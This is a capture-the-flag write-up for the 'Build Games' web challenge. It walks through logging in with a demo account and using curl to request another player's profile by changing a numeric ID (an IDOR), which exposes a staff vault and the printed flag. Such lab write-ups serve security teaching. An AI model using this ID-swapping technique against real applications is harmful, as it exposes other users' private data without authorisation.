# BYPASS CTF 2026 — Recovered Technical Writeup

## A. Challenge Recovery Summary

| Challenge Name | Category | Recovery Status | Flag Available | Evidence Available |
| --- | --- | --- | --- | --- |
| Build Games | Web Exploitation | Solved — Complete Documentation | Yes | Challenge screenshot, original login and dashboard transcript, HTTP 200 response containing flag |

The category is inferred from the observed vulnerability; the official category label was not visible in the screenshot. The recovered flag is supported by the original HTTP response, but competition-platform acceptance is not documented.

## B. Category-wise Technical Writeup

# Web Exploitation

## 1. Build Games

**Points:** 100  
**Author:** devjr

### Challenge Description

> 🎮 Build Games is our brand-new browser arcade — sign in, climb the leaderboard, and play.
>
> Demo account: priya / priya123
>
> Flag format: BYPASS_CTF{...}

**Provided Resources:**

- Challenge URL: `http://20.207.193.56:8081`
- Demo account: `priya` / `priya123`
- Original challenge screenshot: `image(20261228-212636).webp`
- Recovered solving transcript: `Pasted markdown(20261228-212655).md`
- Original login/dashboard terminal output: `Pasted text(3).txt`

[Evidence placement: insert the existing challenge screenshot `image(20261228-212636).webp` here. It shows the original title, author, 100-point value, description, demo account and challenge URL. The displayed flag-input text and 85-solves counter do not establish team acceptance.]

### Solution

#### Challenge Overview

Build Games was an authenticated browser arcade with a player leaderboard, score submission and individual profile cards. The objective was to recover the flag from the private staff account. The vulnerability was Insecure Direct Object Reference (IDOR), a form of broken object-level access control in the player-profile route.

#### Tools Used

- Bash terminal
- `curl` — HTTP requests, redirects and cookie persistence
- `tee` — saved the authenticated HTML
- `grep` — searched the dashboard HTML for routes and relevant elements
- `cat` — inspected the cookie jar
- `sed` — removed CSS from the subsequent comparison outputs

Browser developer tools were suggested initially, but their use was not evidenced in the successful solve. No game-playing or automated score manipulation script was required.

#### Initial Observations

The initial request to the homepage returned HTML containing a sign-in form with method `POST` and action `/login`, fields named `username` and `password`, and a registration link at `/register`. The `/robots.txt` request returned `404 Not Found`. The responses were consistent with an Express-style application, although the server framework and source code were not independently verified.

After authentication, the dashboard showed user `priya` and exposed a link to `/player/8`. The leaderboard displayed ordinary player profile hyperlinks, whereas the staff account was marked private and had no hyperlink. Several players already had scores of 99,999,999, making the private staff account the stronger clue than score manipulation.

#### Technical Analysis

The profile route used a numeric player ID supplied directly in the URL. Hiding the staff player's hyperlink in the leaderboard did not prevent a client from requesting its profile directly. An authenticated demo session could retrieve the staff player object and its private vault by changing the requested object ID. The observed response demonstrates ineffective server-side object authorization on this route; the exact backend implementation is unknown.

#### Solution Walkthrough

**1. Inspect the public application**

The following initial requests were actually recorded:

~~~bash
BASE="http://20.207.193.56:8081"

curl -i "$BASE/"
curl -i "$BASE/robots.txt"
~~~

Relevant response excerpts (omitting styling and unrelated markup):

~~~http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 5436
~~~

~~~html
<form method="post" action="/login">
  <input name="username" placeholder="username" autocomplete="username">
  <input name="password" type="password" placeholder="password" autocomplete="current-password">
  <button class="btn" type="submit">Enter the arcade</button>
</form>
~~~

The second request produced:

~~~text
HTTP/1.1 404 Not Found
Cannot GET /robots.txt
~~~

The HTML provided the login endpoint and field names; robots.txt did not reveal additional routes.

**2. Authenticate using the supplied account**

The historical login command saved the issued session cookie to `buildgames.cookies`:

~~~bash
BASE="http://20.207.193.56:8081"

curl -s -i -c buildgames.cookies \
  -X POST "$BASE/login" \
  --data-urlencode "username=priya" \
  --data-urlencode "password=priya123"
~~~

The recorded response returned a redirect to the authenticated arcade:

~~~http
HTTP/1.1 302 Found
Location: /arcade
Set-Cookie: bg.sid=[session value redacted]; Path=/; HttpOnly; SameSite=Lax
Date: Sun, 27 Dec 2026 15:19:53 GMT
~~~

The active session value has been deliberately omitted from the published excerpt; the original transcript contains it. Authentication succeeded using the provided account, rather than by bypassing the login mechanism.

**3. Inspect the authenticated dashboard and leaderboard**

~~~bash
curl -s -L -b buildgames.cookies "$BASE/" \
  | tee buildgames-dashboard.html

grep -nEi 'fetch|axios|script|admin|flag|score|leaderboard|token|href=|action=|iframe|api/' \
  buildgames-dashboard.html

cat buildgames.cookies
~~~

The dashboard included the player's own card, score form and other profile links. The cookie-jar output confirmed that libcurl had stored the `bg.sid` session cookie. Relevant dashboard observations from the original HTML:

| Player | Profile route / visibility | Best score |
| --- | --- | ---: |
| devjr | `/player/5` | 99,999,999 |
| priya (current account) | `/player/8` | 99,999,999 |
| BuildGamesStaff | No hyperlink; marked private | 999,999 |
| xXnoScopeXx | `/player/2` | 88,120 |
| pixelqueen | `/player/3` | 40,210 |
| retrofox | `/player/4` | 22,890 |

Relevant exact HTML excerpt showing the unusual entry:

~~~html
<td class="rk">#15</td>
<td><span class="av" style="background:hsl(349 70% 55%)">BU</span>BuildGamesStaff <span class="pill">private</span></td>
<td class="muted">—</td>
<td class="score">999,999</td>
~~~

The sequential visible IDs beginning with 2 suggested that the private staff account could correspond to ID 1. This hypothesis redirected the investigation from score submission toward access control.

**4. Request the suspected staff profile**

The historical command requested the suspected profile with the same demo-user cookie:

~~~bash
curl -s -i -b buildgames.cookies "$BASE/player/1"
~~~

The direct request returned the staff account instead of denying access. Relevant actual response excerpts:

~~~http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 5463
ETag: W/"1557-cSKcrUyJunVHOCs6jqWV7gxFS3w"
Date: Sun, 27 Dec 2026 15:26:13 GMT
~~~

~~~html
<title>Player #1</title>
<h2 style="margin:0">BuildGamesStaff <span class="pill">staff</span></h2>
<div class="muted">player id 1 · joined 2026-12-27</div>
<h2 style="margin-top:16px">🔒 Private vault</h2>
<pre>Staff arcade master code: BYPASS_CTF{1d0r_pl4y3r_l0ck3r_1d_sw4p}</pre>
~~~

The response identifies the staff account as player 1 and directly exposes the flag in its private vault. No privileged credentials, session forgery or score update were needed.

**5. Compare ordinary profiles**

The original solving transcript also records requests to the demo user and challenge author's profile. The supplied command echoes contain duplicated terminal-continuation fragments; the commands below retain the intended invocation from the preceding instructions and corresponding observed outputs.

~~~bash
curl -s -b buildgames.cookies "$BASE/player/8" \
  | sed -n '/<\/style>/,$p'

curl -s -b buildgames.cookies "$BASE/player/5" \
  | sed -n '/<\/style>/,$p'
~~~

The corresponding recorded vault contents were:

~~~text
Private locker for priya — nothing shared here.
Private locker for devjr — nothing shared here.
~~~

The comparison confirmed that profiles had a private-vault section; only the staff profile returned the master code. The successful request was read-only.

#### Solution Script / Proof of Concept

The actual login and direct-profile `curl` commands are included in Steps 2 and 4. No standalone script was used; a separate replacement exploit is unnecessary.

#### Result

Using the provided demo-session cookie, the staff profile was retrieved by changing the requested player ID to 1. The server returned HTTP 200 and the flag in the private vault, confirming the IDOR.

**Evidence:** Original platform challenge screenshot; original terminal login response, full authenticated dashboard and staff-player response containing the flag. No screenshot of successful submission or scoreboard acceptance was found.

**Flag:**

`BYPASS_CTF{1d0r_pl4y3r_l0ck3r_1d_sw4p}`

---

## C. Missing Information

- Official platform category label and challenge ordering.
- Flag submission acceptance screenshot or scoreboard record, if available.
- Original standalone HTML and cookie-jar files are not separately available; their relevant contents are preserved in the terminal transcript. The historical session-cookie value is deliberately redacted.
- The supplied screenshot documents the challenge description, not successful flag acceptance.

## D. Recovery Provenance

The challenge description was recovered from the supplied screenshot. The successful methodology, commands and response excerpts were recovered from the supplied conversation transcript and original saved terminal log. Last year's official writeup was used only as a formatting reference. No live challenge infrastructure was accessed or modified, and no screenshots or solution steps were fabricated.
